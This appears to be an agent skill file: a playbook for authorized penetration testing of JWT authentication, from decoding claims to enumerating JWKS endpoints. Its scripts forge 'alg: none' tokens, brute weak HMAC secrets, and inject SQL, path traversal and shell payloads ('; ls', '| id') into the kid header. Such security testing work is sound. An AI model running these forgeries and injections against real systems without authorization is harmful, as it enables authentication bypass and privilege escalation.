---
name: jwt-claim-enumeration
description: >
  Enumerating JWT header claims (alg, kid, jku, x5u), payload claims (sub, role, iss,
  aud), algorithm support testing, key ID enumeration, and JWKS endpoint analysis.
  Use when enumerating JWT token structure and claims in web applications.
---

# JWT Claim Enumeration

## Purpose

Systematically analyze the structure and claims of JSON Web Tokens used by the target
application. JWTs contain header and payload claims that reveal algorithm choices, key
management infrastructure, user roles, issuer details, and authorization scopes. This
intelligence identifies weak algorithms, key confusion opportunities, claim injection
points, and JWKS endpoint exposures that enable further JWT-based attacks.

## Prerequisites

- Authorized scope with target application access
- Valid JWT token(s) obtained through authentication
- jwt_tool (ticarpi) -- `pip3 install jwt_tool` or from GitHub
- PyJWT library -- `pip3 install PyJWT`
- jq for JSON parsing
- Burp Suite with JWT Editor extension
- curl or httpie for API requests
- Python 3.8+ for scripting
- OpenSSL for key inspection

## Core Workflow

### Phase 1 -- JWT Token Collection

Gather JWT tokens from all authentication flows and endpoints.

```bash
# Capture tokens from login response
curl -s -X POST https://TARGET/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"test","password":"test"}' | jq .

# Check common locations for JWT tokens
# Authorization header
curl -sI https://TARGET/api/v1/me -H "Authorization: Bearer TOKEN" | head -5

# Response body
curl -s https://TARGET/api/auth/login -X POST \
  -d '{"username":"test","password":"test"}' | grep -oE "eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+"

# Cookies
curl -sI -c - https://TARGET/login -X POST \
  -d "username=test&password=test" | grep -i "set-cookie.*eyJ"

# URL parameters
curl -sI https://TARGET/callback 2>&1 | grep -oE "token=eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+"

# LocalStorage / JavaScript sources
curl -s https://TARGET/main.js | grep -oE "eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"
```

### Phase 2 -- Header Claim Analysis

Decode and analyze the JWT header (JOSE header) for algorithm and key information.

```bash
# Decode JWT header
echo "TOKEN_HERE" | cut -d. -f1 | base64 -d 2>/dev/null | jq .

# Python comprehensive header analysis
python3 -c "
import base64, json, sys

token = 'TOKEN_HERE'
header_b64 = token.split('.')[0]
# Add padding
header_b64 += '=' * (4 - len(header_b64) % 4)
header = json.loads(base64.urlsafe_b64decode(header_b64))

print('=== JWT Header Claims ===')
print(json.dumps(header, indent=2))

# Analyze each claim
claim_analysis = {
    'alg': {
        'description': 'Signing algorithm',
        'risk': {
            'none': 'CRITICAL - Algorithm none may allow unsigned tokens',
            'HS256': 'Test for HMAC/RSA confusion and weak secrets',
            'HS384': 'Test for weak secrets',
            'HS512': 'Test for weak secrets',
            'RS256': 'Check for key exposure, test alg switching to HS256',
            'RS384': 'Check for key exposure',
            'RS512': 'Check for key exposure',
            'ES256': 'Check ECDSA implementation (nonce reuse)',
            'PS256': 'Generally secure, check key management',
        }
    },
    'kid': {
        'description': 'Key ID - identifies which key to use for verification',
        'risk': 'Test for SQL injection, path traversal, SSRF in kid value'
    },
    'jku': {
        'description': 'JWK Set URL - URL to fetch signing keys',
        'risk': 'SSRF/redirect to attacker-controlled JWKS'
    },
    'x5u': {
        'description': 'X.509 URL - URL to fetch certificate chain',
        'risk': 'SSRF/redirect to attacker-controlled certificate'
    },
    'x5c': {
        'description': 'X.509 Certificate Chain - embedded certificate',
        'risk': 'Check if certificate is validated, test self-signed'
    },
    'typ': {
        'description': 'Token type',
        'risk': 'Usually JWT - check for type confusion'
    },
    'cty': {
        'description': 'Content type for nested JWT',
        'risk': 'Nested JWT may have different validation'
    },
}

for claim, value in header.items():
    info = claim_analysis.get(claim, {'description': 'Unknown claim', 'risk': 'Investigate'})
    print(f'\n{claim}: {value}')
    print(f'  Description: {info[\"description\"]}')
    if isinstance(info.get('risk'), dict):
        risk = info['risk'].get(str(value), 'Unknown algorithm')
        print(f'  Risk: {risk}')
    else:
        print(f'  Risk: {info.get(\"risk\", \"N/A\")}')
"
```

### Phase 3 -- Payload Claim Analysis

Decode and analyze JWT payload claims for authorization and metadata.

```bash
# Decode JWT payload
echo "TOKEN_HERE" | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Comprehensive payload analysis
python3 -c "
import base64, json, time

token = 'TOKEN_HERE'
payload_b64 = token.split('.')[1]
payload_b64 += '=' * (4 - len(payload_b64) % 4)
payload = json.loads(base64.urlsafe_b64decode(payload_b64))

print('=== JWT Payload Claims ===')
print(json.dumps(payload, indent=2))

# Registered claims analysis
registered = {
    'iss': 'Issuer - who created the token',
    'sub': 'Subject - user identifier',
    'aud': 'Audience - intended recipient',
    'exp': 'Expiration time',
    'nbf': 'Not before time',
    'iat': 'Issued at time',
    'jti': 'JWT ID - unique token identifier',
}

print('\n=== Registered Claims ===')
for claim, desc in registered.items():
    val = payload.get(claim)
    if val is not None:
        extra = ''
        if claim in ['exp', 'nbf', 'iat']:
            try:
                ts = time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime(val))
                if claim == 'exp':
                    remaining = val - time.time()
                    extra = f' ({ts}, {remaining/3600:.1f}h remaining)' if remaining > 0 else f' ({ts}, EXPIRED)'
                else:
                    extra = f' ({ts})'
            except:
                pass
        print(f'  {claim}: {val}{extra} -- {desc}')

# Custom/private claims analysis
print('\n=== Custom Claims (Authorization-Relevant) ===')
auth_claims = ['role', 'roles', 'groups', 'permissions', 'scope', 'scopes',
               'admin', 'is_admin', 'privilege', 'level', 'type', 'user_type',
               'org', 'organization', 'tenant', 'team', 'department']
for claim in auth_claims:
    val = payload.get(claim)
    if val is not None:
        print(f'  {claim}: {val} ** AUTHORIZATION CLAIM **')

# All remaining claims
print('\n=== All Other Claims ===')
known = set(list(registered.keys()) + auth_claims)
for claim, val in payload.items():
    if claim not in known:
        print(f'  {claim}: {val}')
"
```

### Phase 4 -- Algorithm Support Enumeration

Test which signing algorithms the server accepts.

```bash
# jwt_tool algorithm testing
python3 jwt_tool.py TOKEN_HERE -M at

# Manual algorithm testing
python3 -c "
import jwt
import json
import requests

original_token = 'TOKEN_HERE'
target = 'https://TARGET/api/v1/me'

# Decode without verification to get payload
payload = jwt.decode(original_token, options={'verify_signature': False})
print(f'Original payload: {json.dumps(payload)}')

# Test 'none' algorithm
algorithms_to_test = ['none', 'None', 'NONE', 'nOnE']
for alg in algorithms_to_test:
    try:
        # Create token with 'none' algorithm
        header = {'alg': alg, 'typ': 'JWT'}
        import base64
        h = base64.urlsafe_b64encode(json.dumps(header).encode()).rstrip(b'=').decode()
        p = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
        none_token = f'{h}.{p}.'
        
        r = requests.get(target, headers={'Authorization': f'Bearer {none_token}'}, timeout=10)
        result = 'ACCEPTED' if r.status_code == 200 else f'REJECTED ({r.status_code})'
        print(f'alg={alg}: {result}')
    except Exception as e:
        print(f'alg={alg}: ERROR {e}')

# Test algorithm confusion (HMAC with RSA public key)
# This requires the server's RSA public key
print('\nNote: Algorithm confusion requires the servers RSA public key')
print('Check JWKS endpoint or certificate for public key')
"
```

### Phase 5 -- JWKS Endpoint Analysis

Discover and analyze JSON Web Key Set endpoints.

```bash
# Common JWKS endpoint locations
for path in /.well-known/jwks.json /jwks.json /jwks /.well-known/openid-configuration \
  /oauth/jwks /auth/jwks /.well-known/keys /api/jwks /certs /oauth2/certs \
  /auth/realms/master/protocol/openid-connect/certs; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET${path}")
  if [ "$code" = "200" ]; then
    echo "[HTTP $code] ${path}"
    curl -s "https://TARGET${path}" | jq .
  fi
done

# Analyze JWKS content
python3 -c "
import requests, json

jwks_url = 'https://TARGET/.well-known/jwks.json'
r = requests.get(jwks_url, timeout=10)
jwks = r.json()

print('=== JWKS Analysis ===')
print(f'Number of keys: {len(jwks.get(\"keys\", []))}')

for i, key in enumerate(jwks.get('keys', [])):
    print(f'\n--- Key {i+1} ---')
    print(f'  Key Type (kty): {key.get(\"kty\")}')
    print(f'  Key ID (kid): {key.get(\"kid\")}')
    print(f'  Algorithm (alg): {key.get(\"alg\")}')
    print(f'  Usage (use): {key.get(\"use\")}')
    print(f'  Key Operations (key_ops): {key.get(\"key_ops\")}')
    
    if key.get('kty') == 'RSA':
        print(f'  Modulus (n): {key.get(\"n\", \"\")[:40]}...')
        print(f'  Exponent (e): {key.get(\"e\")}')
    elif key.get('kty') == 'EC':
        print(f'  Curve (crv): {key.get(\"crv\")}')
        print(f'  X: {key.get(\"x\", \"\")[:30]}...')
        print(f'  Y: {key.get(\"y\", \"\")[:30]}...')
    
    # Check for private key material exposure
    private_fields = ['d', 'p', 'q', 'dp', 'dq', 'qi']
    exposed = [f for f in private_fields if f in key]
    if exposed:
        print(f'  ** CRITICAL: Private key fields exposed: {exposed} **')
"

# Check if jku/x5u in JWT header points to JWKS
python3 -c "
import base64, json

token = 'TOKEN_HERE'
header = json.loads(base64.urlsafe_b64decode(token.split('.')[0] + '=='))
if 'jku' in header:
    print(f'JKU URL: {header[\"jku\"]}')
    print('Test: Can this be redirected to an attacker-controlled URL?')
if 'x5u' in header:
    print(f'X5U URL: {header[\"x5u\"]}')
    print('Test: Can this be redirected to an attacker-controlled URL?')
"
```

### Phase 6 -- Key ID (kid) Enumeration and Injection

Test the kid claim for injection vulnerabilities.

```bash
python3 -c "
import jwt, json, requests, base64

target = 'https://TARGET/api/v1/me'
original_token = 'TOKEN_HERE'
payload = jwt.decode(original_token, options={'verify_signature': False})
original_header = jwt.get_unverified_header(original_token)

print(f'Original kid: {original_header.get(\"kid\", \"Not present\")}')

# Test kid values for injection
kid_payloads = [
    # SQL injection
    \"' OR '1'='1\",
    \"' UNION SELECT 'secret_key' -- \",
    
    # Path traversal
    '../../../dev/null',
    '/dev/null',
    '../../../etc/hostname',
    '../../public/css/style.css',
    
    # Empty / special values
    '',
    'null',
    '0',
    '../../../../../../dev/null',
    
    # Command injection (if kid is used in exec)
    '; ls',
    '| id',
]

print('\n=== kid Injection Testing ===')
for kid_val in kid_payloads:
    # Create token with manipulated kid
    header = dict(original_header)
    header['kid'] = kid_val
    
    try:
        # For HMAC algorithms, try signing with empty/known secrets
        if header.get('alg', '').startswith('HS'):
            for secret in ['', ' ', 'secret', 'key', 'null']:
                test_token = jwt.encode(payload, secret, algorithm='HS256', headers=header)
                r = requests.get(target, headers={'Authorization': f'Bearer {test_token}'}, timeout=10)
                if r.status_code == 200:
                    print(f'  ACCEPTED: kid={kid_val} secret={repr(secret)}')
                    break
            else:
                print(f'  Rejected: kid={kid_val}')
        else:
            print(f'  kid={kid_val} (requires RSA key for signing)')
    except Exception as e:
        print(f'  Error: kid={kid_val} -> {str(e)[:60]}')
"
```

### Phase 7 -- Token Lifecycle and Claim Manipulation Testing

Test token expiration, refresh, and claim modification behavior.

```bash
python3 -c "
import jwt, json, requests, time, base64

target = 'https://TARGET/api/v1/me'
original_token = 'TOKEN_HERE'
payload = jwt.decode(original_token, options={'verify_signature': False})
header = jwt.get_unverified_header(original_token)

print('=== Token Lifecycle Analysis ===')

# Check expiration enforcement
exp = payload.get('exp')
if exp:
    remaining = exp - time.time()
    print(f'Token expires in: {remaining/3600:.1f} hours')
    print(f'Expiration: {time.strftime(\"%Y-%m-%d %H:%M:%S\", time.gmtime(exp))}')

# Check for token refresh endpoint
refresh_endpoints = ['/api/auth/refresh', '/api/token/refresh', '/oauth/token',
                     '/auth/refresh', '/api/v1/auth/refresh']
for ep in refresh_endpoints:
    r = requests.post(f'https://TARGET{ep}',
        headers={'Authorization': f'Bearer {original_token}'},
        timeout=10)
    if r.status_code != 404:
        print(f'Refresh endpoint: {ep} -> HTTP {r.status_code}')

# Check token revocation
revoke_endpoints = ['/api/auth/logout', '/api/token/revoke', '/oauth/revoke',
                    '/auth/logout', '/api/v1/auth/revoke']
for ep in revoke_endpoints:
    r = requests.post(f'https://TARGET{ep}',
        headers={'Authorization': f'Bearer {original_token}'},
        timeout=10)
    if r.status_code != 404:
        print(f'Revocation endpoint: {ep} -> HTTP {r.status_code}')

# List claims that could be modified for privilege escalation
print('\n=== Modifiable Claims for Privilege Escalation ===')
escalation_claims = {
    'role': 'admin',
    'roles': ['admin'],
    'is_admin': True,
    'admin': True,
    'permissions': ['*'],
    'scope': 'admin read write',
    'group': 'administrators',
    'user_type': 'admin',
}
for claim, target_val in escalation_claims.items():
    if claim in payload:
        print(f'  {claim}: current={payload[claim]} -> target={target_val}')
"
```

## Quick Reference

| Task | Command |
|------|---------|
| Decode JWT header | `echo TOKEN \| cut -d. -f1 \| base64 -d \| jq .` |
| Decode JWT payload | `echo TOKEN \| cut -d. -f2 \| base64 -d \| jq .` |
| jwt_tool scan | `python3 jwt_tool.py TOKEN -M at` |
| JWKS discovery | `curl -s TARGET/.well-known/jwks.json \| jq .` |
| OIDC config | `curl -s TARGET/.well-known/openid-configuration \| jq .` |
| Check alg none | `jwt_tool.py TOKEN -X a` |
| kid injection | `jwt_tool.py TOKEN -I -hc kid -hv "../../dev/null"` |
| Token expiry check | `echo TOKEN \| cut -d. -f2 \| base64 -d \| jq .exp` |

## Constraints

- Only analyze tokens obtained through authorized access
- Do not attempt to crack production JWT signing keys without authorization
- kid injection testing may trigger backend errors -- coordinate with team
- Document all header and payload claims with their values
- Record the JWKS endpoint URL and all exposed keys
- Flag any private key material found in JWKS responses immediately
- Note algorithm, key length, and expiration time for risk assessment
- Do not reuse manipulated tokens outside the authorized testing scope
